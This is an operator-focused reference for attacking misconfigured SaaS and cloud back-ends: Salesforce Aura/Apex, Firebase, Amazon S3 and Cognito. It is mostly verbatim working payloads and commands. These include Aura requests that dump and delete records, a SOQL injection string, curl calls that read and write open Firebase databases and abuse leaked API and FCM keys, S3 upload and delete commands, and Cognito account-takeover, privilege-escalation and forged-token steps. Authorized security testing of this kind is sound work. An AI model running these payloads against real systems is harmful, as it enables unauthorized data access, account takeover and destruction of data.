# Cloud & SaaS Misconfiguration Reference

Operator-focused reference for attacking SaaS and cloud back-ends: Salesforce (Lightning/Aura, Apex, SOQL), Firebase (RTDB, Firestore, Identity Toolkit, FCM), Amazon S3 buckets, and Amazon Cognito (User Pools, Identity Pools, federation). Read this when a target exposes a `firebaseConfig`, an Aura/`/sfsites/aura` path, an S3 bucket URL, or Cognito `UserPoolID`/`IdentityPoolId` artifacts — or whenever recon turns up SaaS/cloud keys to validate. Each section carries verbatim request payloads, CLI commands, dorks, and a focused checklist. Destructive operations (delete/mass-write) are flagged — avoid them in bug-bounty scope unless explicitly authorized.

## Contents
- Salesforce Hacking (Aura/Lightning, Apex controllers, SOQL injection)
- Firebase (firebaseConfig recon, RTDB, Firestore, Identity Toolkit, FCM)
- Amazon S3 Bucket Misconfigurations
- Amazon Cognito Misconfigurations (User Pools, IdP/Federation, Identity Pools)

---

## Salesforce Hacking

Salesforce CRM is delivered as customizable SaaS. Apps are built with **Lightning Component Framework** (UI, AngularJS/React-like), **Apex** (Java-like server language), and **Visualforce** (HTML-like markup + Apex/JS). Two distinct attack surfaces: the web-app layer (classic web pentest skills) and the software/admin layer (separate data + user access controls that, when misconfigured, yield Improper Authorization and data leaks).

### Core Vuln Classes
- **Improper Authorization** — over-permissive record/object permissions or Apex methods (`@RemoteAction`, `@AuraEnabled`) that bypass UI permission checks. Retrieving records as a **Guest User** (unauthenticated) is critical.
- **SOQL Injection** — SOQL is SELECT-only; unsanitized user input lets attacker widen the query to pull more records than allowed.

### Terminology
- **Objects** = tables. Standard (Salesforce-provided) vs Custom (org-created, suffix `__c`).
- **Fields** = columns. **Records** = rows.
- **Controllers** = functions/Actions retrieving data. Standard (built-in) vs Custom (org Apex, `apex://` prefix).
- **Guest User** = unauthenticated user.

### Aura/Lightning HTTP Request Anatomy
POST params: `message`, `aura.context`, `aura.pageURI`, `aura.token`. Attack the `message` param — specifically its `descriptor` and `params` key-value pairs.

Controller descriptor formats:
```apex
STANDARD CONTROLLER:
aura://RecordUiController/ACTION$getObjectInfo
CUSTOM CONTROLLER:
apex://New_Sales_Controller/ACTION$getSalesData
```

### Detection / Pre-Check
- Browse via Burp/ZAP; look for Aura paths in HTTP history: `/s/sfsites/aura`, `/aura`, `/sfsites/aura`.
- POST to those paths in Repeater; Salesforce backend confirmed by response patterns: `"actions":[`, `aura:clientOutOfSync`, `aura:invalidSession`.

### Reconnaissance
- **Standard objects**: pull the list from Salesforce SOAP API docs → `objects.txt`.
- **Custom objects**: hunt names ending in `__c`; use `getObjectInfo` and `getHostConfig` actions to enumerate → add to `objects.txt`.
- **Standard controllers/actions**: inspect `app.js` / `aura_prod.js`, grep for `componentService.initControllerDefs([{`.
- **Custom controllers/actions**: inspect JS + requests for descriptors starting `apex://`.

### Fuzzing Actions (Burp Intruder over objects.txt; replace `***`)
`getObjectInfo`:
```json
{"actions":[{"id":"1;a","descriptor":"aura://RecordUiController/ACTION$getObjectInfo","params":{"objectApiName":"***"}}]}
```
`getConfigData`:
```json
{"actions":[{"id":"1;a","descriptor":"aura://HostConfigController/ACTION$getConfigData","params":{}}]}
```
`getListsByObjectName`:
```json
{"actions":[{"id":"1;a","descriptor":"aura://ListUiController/ACTION$getListsByObjectName","params":{"objectApiName":"***"}}]}
```

### Retrieving Records (Org-Wide Sharing Misconfig)
`getItems` (list records):
```json
{"actions":[{"id":"123;a","descriptor":"serviceComponent://ui.force.components.controllers.lists.selectableListDataProvider.SelectableListDataProviderController/ACTION$getItems","params":{"entityNameOrId":"***","layoutType":"FULL","pageSize":100,"currentPage":0}}]}
```
`getRecord` (specific record):
```json
{"actions":[{"id":"123;a","descriptor":"serviceComponent://ui.force.components.controllers.detail.DetailController/ACTION$getRecord","params":{"recordId":"***"}}]}
```

### Custom Controller Abuse
Read:
```json
{"actions":[{"id":"1;a","descriptor":"apex://New_Sales_Controller/ACTION$getSalesData","params":{}}]}
```
Delete (destructive — avoid in BB unless authorized):
```json
{"actions":[{"id":"1;a","descriptor":"apex://New_Sales_Controller/ACTION$deleteSalesDataById","params":{"id":"***"}}]}
```

### SOQL Injection
Inspect requests for SOQL queries, then break out of the string literal:
```
name=test%') OR (Name LIKE '
```
Resulting injected query:
```sql
SELECT Id FROM Contact WHERE (IsDeleted = false AND Name LIKE '%test%') OR (Name LIKE '%')
```

### Tooling / References
SRET (Salesforce Recon & Exploitation Toolkit), `poc_salesforce_lightning` (moniik), enumerated.de Salesforce class list, Salesforce SOAP API standard-objects list.

---

## Firebase

### Recon — Exposed `firebaseConfig`
Hunt JS/HTML for the config block (apiKey, authDomain, databaseURL, projectId, storageBucket, messagingSenderId, appId):
```javascript
var firebaseConfig = {
  apiKey: "AIzaSy...",
  authDomain: "<proj>.firebaseapp.com",
  databaseURL: "https://<proj>.firebaseio.com",
  projectId: "<proj>",
  storageBucket: "<proj>.appspot.com",
  messagingSenderId: "...",
  appId: "..."
};
```

### Realtime Database (RTDB) — Unauthenticated Read/Write
Read (open `.read` rules dump entire DB):
```bash
curl -s "https://$PROJECT_ID-default-rtdb.firebaseio.com/.json"
# or legacy: curl "https://<proj>.firebaseio.com/.json"
```
Write PoC (open `.write` rules — benign marker only):
```bash
curl "https://<proj>.firebaseio.com/poc1.json" -XPUT -d '{"attacker":"maliciousdata"}'
```
```python
import requests
requests.put("https://<proj>.firebaseio.com/.json", json={"Exploit":"Successful"})
```

### Firestore — Unauthenticated Read
```bash
curl -s "https://firestore.googleapis.com/v1/projects/$PROJECT_ID/databases/(default)/documents?key=$API_KEY"
```

### Identity Toolkit — Auth Issues
Sign in with password (test creds / brute target):
```bash
curl -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=$API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"email":"test@target.com","password":"test","returnSecureToken":true}'
```
Anonymous signup (self-registration enabled):
```bash
curl -X POST "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" -d '{}'
```
API-key restriction / Referrer bypass (server-side curl ignores HTTP-referrer allowlist):
```bash
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"returnSecureToken":true}' \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY"
```
Multi-Tenant identity abuse (sign up against a target tenantId):
```bash
curl -s -X POST -H "Content-Type: application/json" \
  -d '{"tenantId":"'$TENANT_ID'","returnSecureToken":true}' \
  "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY"
```

### Firebase Cloud Messaging (FCM) — Leaked Server Key
A leaked `Authorization: key=AI...` (legacy FCM server key) lets you send pushes to all devices:
```bash
curl -s -X POST --header "Authorization: key=AI..." --header "Content-Type:application/json" \
  'https://fcm.googleapis.com/fcm/send' -d '{"registration_ids":["1"]}'
```

### Firebase Checklist
- [ ] Grep bundles/APK for `firebaseConfig`, `databaseURL`, `AIzaSy...` API keys, FCM server keys.
- [ ] RTDB `.json` read + benign `.json` PUT write.
- [ ] Firestore documents read with leaked API key.
- [ ] Identity Toolkit anonymous `accounts:signUp` (self-reg).
- [ ] API-key referrer-restriction bypass via curl.
- [ ] Multi-tenant `tenantId` signup abuse.
- [ ] FCM `fcm/send` with leaked server key.

---

## Amazon S3 Bucket Misconfigurations

### AWS CLI Setup & Interaction
```sh
aws configure
```
```sh
aws s3 ls s3://bucket-name                       # list contents (public-read)
aws s3 cp s3://bucket-name/file.png ./           # download
aws s3 cp ./localfile.txt s3://bucket-name/poc.txt   # upload (public-write PoC)
aws s3 cp test.txt s3://bucket_name              # copy
aws s3 mv test.txt s3://bucket_name              # move
aws s3 rm s3://qa-media.company/fileName.txt     # delete (destructive — avoid)
aws s3 sync . s3://[bucketname]                  # dump data (avoid mass writes)
```
Add `--no-sign-request` to test anonymous/unauthenticated access. Listing + anonymous write are the high-signal wins; avoid `rm`/mass `sync` (destructive).

### Checklist
- [ ] S3 content listing (anonymous `s3:ListBucket`).
- [ ] Users can upload arbitrary files without limits (public `s3:PutObject`).
- [ ] No authentication on bucket — accessible by any user.
- [ ] S3 pre-signed URL misconfiguration.

### Tools
S3Scanner, Lazy S3 (nahamsec), bucket_finder, awsbucketdump (AWS Cred Scanner), sandcastle, Mass3, DumpsterDiver, s3-buckets-finder (gwen001).

---

## Amazon Cognito Misconfigurations

Cognito = **User Pools** (sign-up/sign-in) + **Identity Pools** (AWS resource access via temp creds). Misconfig → account takeover, privilege escalation, unauthorized AWS access.

### User Pool Attacks
- [ ] **Detect usage**: extract `UserPoolID` / `ClientId` from JS/HTML or the signup/login flow.
- [ ] **Zero-click ATO via email update before verification** (Flickr-style): change email to an already-registered victim address, then log in with the new email pre-verification. Try case variations (`Victim@gmail.com` vs `victim@gmail.com`).
  ```bash
  aws cognito-idp admin-update-user-attributes --user-pool-id <pool> --username <user> --user-attributes Name="email",Value="Victim@gmail.com"
  ```
- [ ] **Privilege escalation via custom attribute write**:
  ```bash
  aws cognito-idp admin-update-user-attributes --user-pool-id <pool> --username <user> --user-attributes Name="custom:role",Value="admin"
  ```
- [ ] **Auth bypass via self-signup API** (if self-registration left enabled):
  ```bash
  aws cognito-idp sign-up --client-id <client-id> --username <user> --password <pass>
  aws cognito-idp confirm-sign-up --client-id <id> --username <user> --confirmation-code <code> --region <region>
  ```
- [ ] **Unverified email/phone attributes**: no email verification → duplicate registration, account overwrite, ATO. Email-as-alias + duplicate new user → alias transfers, un-verifying the original user.
- [ ] **Insecure callback URLs** (OAuth2/OIDC): HTTP instead of HTTPS (except `http://localhost`), wildcard URLs (`*`, `*.example.com`), weak redirect_uri validation.
- [ ] **MFA enforcement bypass**: authenticate without supplying MFA after password; check if a standard user can disable MFA (unintended permission).
- [ ] **Password reset / recovery**: race conditions or token replay in reset flow.
- [ ] **Misconfigured attribute read/write perms**: UI blocks editing (e.g. email) but the API still allows it if write permission is enabled — change via API directly.
- [ ] **Token revocation issues**: Cognito revokes the code but the app's API keeps honoring it.
- [ ] **Token integrity issues**: `IdToken` validated for expiry but NOT bound to the specific session/user → token from one session reused for another (AWS Cognito Chaos flaw).

### Third-Party IdP / Federation Attacks
- [ ] **Arbitrary identity-token acceptance**: forge an OIDC JWT with your own IdP (Keycloak/Auth0), set `iss` to the target's expected issuer, set `aud` to the Cognito client ID.
  ```bash
  curl -X POST https://<domain>.auth.<region>.amazoncognito.com/oauth2/token \
    -H "Content-Type: application/x-www-form-urlencoded" \
    -d "grant_type=authorization_code&code=...&redirect_uri=..." \
    -H "Authorization: Bearer <your_forged_token>"
  ```
- [ ] **IdP role injection via claims mapping**: if IdP role claims map to AWS roles/Cognito groups unvalidated, inject elevated claims `"custom:role": "admin"` from an IdP you control.
- [ ] **Scope/claims overreach**: request excessive scopes and inspect returned claims:
  ```
  scope=openid profile email aws.cognito.signin.user.admin
  ```

### Identity Pool Attacks
- [ ] **Dorks** (find Identity Pool IDs in client code):
  ```
  IdentityPoolId
  Aws_cognito_identity_pool_id
  Identity Pool Id
  AWSCognitoIdentityService
  clientId
  client_id
  aws_user_pools_web_client_id
  ```
- [ ] **Leaked Identity Pool ID → temp AWS creds**: generate creds, then enumerate IAM perms with `enumerate-iam` / ScoutSuite. Watch for over-permissive unauthenticated role.
  ```bash
  aws cognito-identity get-id --identity-pool-id '[IdentityPoolId]' --logins "cognito-idp.{region}.amazonaws.com/{UserPoolId}={idToken}"
  aws cognito-identity get-credentials-for-identity --identity-id '{IdentityId}' --logins "cognito-idp.{region}.amazonaws.com/{UserPoolId}={idToken}"
  ```

### Cognito + Google OAuth Chain (token-refresh email leak)
1. User signs in via Google → Cognito returns IdToken containing Google `user_id`.
2. App links `user_id` ↔ email via `/v1/user/connect` (using the IdToken).
3. User updates email → Cognito `UpdateUserAttributes` marks it **unverified**.
4. User refreshes token with RefreshToken → new IdToken embeds the **unverified** email regardless of verification status → ATO/identity confusion if app trusts the token email.

### Tooling
AWS CLI, Burp Suite, `enumerate-iam`, ScoutSuite, CloudGoat (practice). Verify pool settings: disable self-signup if unneeded; restrict attribute write permissions.
